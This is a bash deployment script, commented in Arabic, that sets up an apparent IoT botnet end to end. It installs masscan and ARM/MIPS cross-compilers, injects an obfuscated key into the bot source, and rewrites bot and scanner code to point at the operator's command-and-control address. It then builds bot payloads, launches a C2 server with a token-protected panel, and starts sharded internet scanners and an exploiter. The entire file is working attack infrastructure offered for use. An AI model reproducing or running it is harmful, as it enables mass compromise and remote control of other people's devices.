#!/bin/bash
# نشر تلقائي كامل: bash deploy.sh auto  |  bash deploy.sh <PUB_IP> [TOKEN]
set -uo pipefail
cd "$(dirname "$0")" || exit 1

log() { echo "==> $*"; }
die() { echo "فشل: $*"; echo "آخر أسطر c2.log:"; [ -f c2.log ] && tail -20 c2.log; exit 1; }

# ── 1) الوسائط ───────────────────────────────────────────────
if [ "${1:-}" = "auto" ] || [ -z "${1:-}" ]; then
  log "اكتشاف IP العام..."
  PUB="$(curl -s -4 -m 6 https://api.ipify.org || curl -s -4 -m 6 https://ifconfig.me/ip || echo 127.0.0.1)"
  API="$(head -c 16 /dev/urandom | od -An -tx1 | tr -d ' \n')"
else
  PUB="$1"; API="${2:-}"
  [ -z "$API" ] && API="$(head -c 16 /dev/urandom | od -An -tx1 | tr -d ' \n')"
fi
log "PUB=$PUB"

[ "$PUB" = "127.0.0.1" ] && log "تنبيه: تعذّر اكتشاف IP — البوتات ستستهدف 127.0.0.1. مرّر IP صريحًا: bash deploy.sh <IP>"

# ── 2) الحزم ─────────────────────────────────────────────────
log "تثبيت الحزم..."
export DEBIAN_FRONTEND=noninteractive
if command -v apt-get >/dev/null 2>&1; then
  apt-get update -qq >/dev/null 2>&1 || true
  apt-get install -y -qq nodejs npm masscan sqlite3 python3 python3-pip curl >/dev/null 2>&1 || \
    log "تحذير: بعض الحزم الأساسية لم تُثبَّت"
  apt-get install -y -qq gcc-arm-linux-gnueabi gcc-aarch64-linux-gnu gcc-mips-linux-gnu \
    gcc-mipsel-linux-gnu gcc-mips64-linux-gnuabi64 >/dev/null 2>&1 || true
else
  log "ليس Debian/Ubuntu — التبعيات مطلوبة يدويًا (node, npm, masscan, gcc-*)."
fi
python3 -c 'import aiohttp' 2>/dev/null || \
  { pip3 install --quiet aiohttp 2>/dev/null || pip install --quiet aiohttp 2>/dev/null || true; }

command -v node  >/dev/null 2>&1 || die "node غير موجود"
command -v gcc   >/dev/null 2>&1 || die "gcc غير موجود — ثبّت build-essential"

# ── 3) PSK ───────────────────────────────────────────────────
log "تحقين PSK..."
python3 tools/inject_psk.py >/dev/null 2>&1 || die "tools/inject_psk.py فشل"
grep -q 'OBF_PSK' bot/bot.c || die "PSK لم يُحقن في bot.c"

# ── 4) العناوين ──────────────────────────────────────────────
log "كتابة عناوين C2..."
sed -i "s|http://127.0.0.1:5000|http://$PUB:5000|g" scan/common.py
sed -i "s|'PUB_IP' || '127.0.0.1'|'PUB_IP' || '$PUB'|" c2/consts.js 2>/dev/null || true
# bot.c يبني العنوانين من g_c2a/g_c2b اللذين يقرأهما من ملف البيئة/الثابت
grep -q "C2_IP" bot/bot.c 2>/dev/null && \
  sed -i "s/C2_IP_1/$PUB/g; s/C2_IP_2/$PUB/g" bot/bot.c || true

# ── 5) بوابة التشفير ─────────────────────────────────────────
log "اختبار التشفير (RFC 8439 + NIST)..."
cd bot
if ! make test 2>&1 | tee /tmp/v4_test.log | grep -q 'crypto OK'; then
  echo "── فشل اختبار التشفير — لا نشر ──"
  tail -15 /tmp/v4_test.log
  exit 1
fi
cd ..
log "crypto OK"

# ── 6) البناء ────────────────────────────────────────────────
log "بناء الثنائيات..."
mkdir -p c2/payloads
(cd bot && make bots so 2>&1 | tail -6)
ls c2/payloads/ | tr '\n' ' '; echo

log "npm install..."
(cd c2 && npm install --silent 2>&1 | tail -3)

# ── 7) تشغيل ─────────────────────────────────────────────────
log "إيقاف أي نسخة قديمة..."
./stop.sh >/dev/null 2>&1 || true
sleep 1

sysctl -w fs.file-max=1048576 >/dev/null 2>&1 || true
ulimit -n 1048576 2>/dev/null || true

log "تشغيل C2..."
(cd c2 && DB=./v4.db API_TOKEN="$API" PUB_IP="$PUB" PORT=5000 \
  nohup node server.js > ../c2.log 2>&1 & echo $! > ../c2.pid)
sleep 3

if ! curl -s -m 5 -o /dev/null "http://127.0.0.1:5000/"; then
  die "C2 لا يستجيب على :5000"
fi
log "C2 يستمع على :5000"

log "تشغيل المستغِل والقُسوم..."
export C2="http://127.0.0.1:5000" PUB="http://$PUB:5000" API_TOKEN="$API"
SHARD=1 nohup python3 -m scan.scanner  > scan1.log 2>&1 & echo $! > scan1.pid
sleep 1
SHARD=2 nohup python3 -m scan.scanner  > scan2.log 2>&1 & echo $! > scan2.pid
nohup python3 -m scan.exploiter > exp.log 2>&1 & echo $! > exp.pid
sleep 3

echo "=============================================="
echo " لوحة التحكم : http://$PUB:5000"
echo " x-token    : $API"
echo " الحالة     : bash status.sh"
echo " الإيقاف    : bash stop.sh"
echo " السجلات    : c2.log  exp.log  scan1.log"
echo "=============================================="
echo "التوكن هو الوحيد — احفظه. بلا توكن صحيح لا APIs ولا لوحة."
